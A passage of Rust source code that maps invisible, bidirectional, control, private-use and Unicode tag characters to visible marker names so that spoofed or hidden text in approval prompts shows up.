    format!("\u{27E8}{inner}\u{27E9}")
}

fn codepoint_name(ch: char, name: &str) -> String {
    format!("U+{:04X} {name}", ch as u32)
}

/// A space that is not the ASCII one but draws as a space.
fn is_unusual_space(cp: u32) -> bool {
    matches!(
        cp,
        0x00A0 | 0x1680 | 0x2000..=0x200A | 0x202F | 0x205F | 0x3000
    )
}

/// A character a word or an emoji can be joined to: not ASCII, and drawn (or the emoji selector
/// a joiner follows in a sequence such as a heart on fire).
fn joins(ch: char) -> bool {
    !ch.is_ascii() && (marker_name(ch).is_none() || matches!(ch as u32, 0xFE0E | 0xFE0F))
}

/// Whether a marked character stays as it is in a title, reason or source ([`Tier::Prose`]).
fn prose_keeps(ch: char, before: Option<char>, after: Option<char>) -> bool {
    let cp = ch as u32;
    if is_unusual_space(cp) {
        return true;
    }
    match cp {
        // A joiner inside a word (Persian, Indic scripts) or an emoji sequence.
        0x200C | 0x200D => before.is_some_and(joins) && after.is_some_and(joins),
        // A selector on the character it styles (an emoji, a CJK variant, a keycap).
        0xFE00..=0xFE0F => {
            before.is_some_and(|before| !before.is_ascii() && marker_name(before).is_none())
                || after == Some('\u{20E3}')
        }
        _ => false,
    }
}

/// The name of the marker for a character that can hide, spoof, reorder or control approval
/// text; `None` for ordinary visible characters, tab and newline.
fn marker_name(ch: char) -> Option<String> {
    let cp = ch as u32;
    // Ordinary tab and newline stay; every other C0 control, DEL and the C1 controls are marked.
    if ch == '\t' || ch == '\n' {
        return None;
    }
    if cp <= 0x1F {
        let name = match cp {
            0x00 => "NUL",
            0x01 => "SOH",
            0x02 => "STX",
            0x03 => "ETX",
            0x04 => "EOT",
            0x05 => "ENQ",
            0x06 => "ACK",
            0x07 => "BEL",
            0x08 => "BS",
            0x0B => "VT",
            0x0C => "FF",
            0x0D => "CR",
            0x0E => "SO",
            0x0F => "SI",
            0x10 => "DLE",
            0x11 => "DC1",
            0x12 => "DC2",
            0x13 => "DC3",
            0x14 => "DC4",
            0x15 => "NAK",
            0x16 => "SYN",
            0x17 => "ETB",
            0x18 => "CAN",
            0x19 => "EM",
            0x1A => "SUB",
            // The start of every 7-bit terminal escape sequence. Only the ESC is marked: what
            // follows it is printable and stays text.
            0x1B => "ESC",
            0x1C => "FS",
            0x1D => "GS",
            0x1E => "RS",
            0x1F => "US",
            _ => unreachable!(),
        };
        return Some(codepoint_name(ch, name));
    }
    if cp == 0x7F {
        return Some(codepoint_name(ch, "DEL"));
    }
    if (0x80..=0x9F).contains(&cp) {
        let name = match cp {
            0x80 => "PAD",
            0x81 => "HOP",
            0x82 => "BPH",
            0x83 => "NBH",
            0x84 => "IND",
            0x85 => "NEL",
            0x86 => "SSA",
            0x87 => "ESA",
            0x88 => "HTS",
            0x89 => "HTJ",
            0x8A => "VTS",
            0x8B => "PLD",
            0x8C => "PLU",
            0x8D => "RI",
            0x8E => "SS2",
            0x8F => "SS3",
            0x90 => "DCS",
            0x91 => "PU1",
            0x92 => "PU2",
            0x93 => "STS",
            0x94 => "CCH",
            0x95 => "MW",
            0x96 => "SPA",
            0x97 => "EPA",
            0x98 => "SOS",
            0x99 => "SGCI",
            0x9A => "SCI",
            0x9B => "CSI",
            0x9C => "ST",
            0x9D => "OSC",
            0x9E => "PM",
            0x9F => "APC",
            _ => unreachable!(),
        };
        return Some(codepoint_name(ch, name));
    }

    // Fast path for ordinary printable ASCII (`0x20..=0x7E`).
    if cp < 0xA0 {
        return None;
    }

    // Named bidi controls, zero-width/format chars, unusual spaces, and invisible fillers.
    let named = match cp {
        // Unusual / non-ASCII spaces and invisible line/paragraph separators.
        0x00A0 => Some("NBSP"),
        0x1680 => Some("OSPM"),
        0x2000 => Some("NQSP"),
        0x2001 => Some("MQSP"),
        0x2002 => Some("ENSP"),
        0x2003 => Some("EMSP"),
        0x2004 => Some("3/MSP"),
        0x2005 => Some("4/MSP"),
        0x2006 => Some("6/MSP"),
        0x2007 => Some("FSP"),
        0x2008 => Some("PSP"),
        0x2009 => Some("THSP"),
        0x200A => Some("HSP"),
        0x2028 => Some("LS"),
        0x2029 => Some("PS"),
        0x202F => Some("NNBSP"),
        0x205F => Some("MMSP"),
        0x2800 => Some("BRAILLE BLANK"),
        0x3000 => Some("IDSP"),

        // Bidirectional (direction-changing) format characters (Trojan Source / spoofing).
        0x061C => Some("ALM"),
        0x200E => Some("LRM"),
        0x200F => Some("RLM"),
        0x202A => Some("LRE"),
        0x202B => Some("RLE"),
        0x202C => Some("PDF"),
        0x202D => Some("LRO"),
        0x202E => Some("RLO"),
        0x2066 => Some("LRI"),
        0x2067 => Some("RLI"),
        0x2068 => Some("FSI"),
        0x2069 => Some("PDI"),

        // Zero-width, soft hyphen, BOM, joiners, fillers, and deprecated format controls.
        0x00AD => Some("SHY"),
        0x034F => Some("CGJ"),
        0x115F => Some("HCF"),
        0x1160 => Some("HJF"),
        0x17B4 => Some("KVAQ"),
        0x17B5 => Some("KVAA"),
        0x180B => Some("FVS1"),
        0x180C => Some("FVS2"),
        0x180D => Some("FVS3"),
        0x180E => Some("MVS"),
        0x180F => Some("FVS4"),
        0x200B => Some("ZWSP"),
        0x200C => Some("ZWNJ"),
        0x200D => Some("ZWJ"),
        0x2060 => Some("WJ"),
        0x2061 => Some("FA"),
        0x2062 => Some("IT"),
        0x2063 => Some("IS"),
        0x2064 => Some("IP"),
        0x206A => Some("ISS"),
        0x206B => Some("ASS"),
        0x206C => Some("IAFS"),
        0x206D => Some("AAFS"),
        0x206E => Some("NADS"),
        0x206F => Some("NODS"),
        0x3164 => Some("HF"),
        0xFEFF => Some("BOM"),
        0xFFA0 => Some("HWHF"),
        // Unassigned code points that fonts draw as nothing (Default_Ignorable_Code_Point).
        0x2065 | 0xFFF0..=0xFFF8 => Some("INVISIBLE"),
        0xFFF9 => Some("IAA"),
        0xFFFA => Some("IAS"),
        0xFFFB => Some("IAT"),
        0xFFFC => Some("OBJ"),

        // The brackets a marker and a gap are written in: marked when the text itself holds
        // them, so nothing in the text can pass for a marker or a gap.
        0x27E8 | 0x27E9 => Some("BRACKET"),

        // Private-use characters: a font draws its own picture for one or nothing at all, and
        // U+E000 is the mark the chat's Markdown reads a code block's Run button from
        // (apps/desktop/src/app/native_chat/code_block.rs).
        0xE000..=0xF8FF | 0xF0000..=0xFFFFD | 0x100000..=0x10FFFD => Some("PRIVATE USE"),

        // Remaining Unicode Format (Cf) characters across Arabic, Syriac, Kaithi, Egyptian,
        // Shorthand, and Musical blocks.
        0x0600..=0x0605
        | 0x06DD
        | 0x070F
        | 0x0890..=0x0891
        | 0x08E2
        | 0x110BD
        | 0x110CD
        | 0x13430..=0x1343F
        | 0x1BCA0..=0x1BCA3
        | 0x1D173..=0x1D17A => Some("CF"),

        // Unicode noncharacters.
        0xFDD0..=0xFDEF => Some("NONCHAR"),
        _ if (cp & 0xFFFE) == 0xFFFE => Some("NONCHAR"),
        _ => None,
    };
    if let Some(name) = named {
        return Some(codepoint_name(ch, name));
    }

    // Variation selectors (U+FE00..=U+FE0F and U+E0100..=U+E01EF).
    if (0xFE00..=0xFE0F).contains(&cp) {
        return Some(codepoint_name(ch, &format!("VS{}", cp - 0xFE00 + 1)));
    }
    if (0xE0100..=0xE01EF).contains(&cp) {
        return Some(codepoint_name(ch, &format!("VS{}", cp - 0xE0100 + 17)));
    }

    // Unicode Tags block (U+E0000..=U+E007F): invisible ASCII tag smuggling.
    if (0xE0000..=0xE007F).contains(&cp) {
        if cp == 0xE0001 {
            return Some(codepoint_name(ch, "LANG TAG"));
        }
        if cp == 0xE007F {
            return Some(codepoint_name(ch, "CANCEL TAG"));
        }
        if (0xE0020..=0xE007E).contains(&cp) {
            let ascii = (cp - 0xE0000) as u8 as char;
            return Some(codepoint_name(ch, &format!("TAG '{ascii}'")));
        }
        return Some(codepoint_name(ch, "TAG"));
    }

    // The rest of U+E0000..=U+E0FFF: unassigned, and drawn as nothing by fonts
    // (Default_Ignorable_Code_Point), so 3,600 more invisible values that could carry data.
    if (0xE0000..=0xE0FFF).contains(&cp) {
        return Some(codepoint_name(ch, "INVISIBLE"));
    }

    None
}
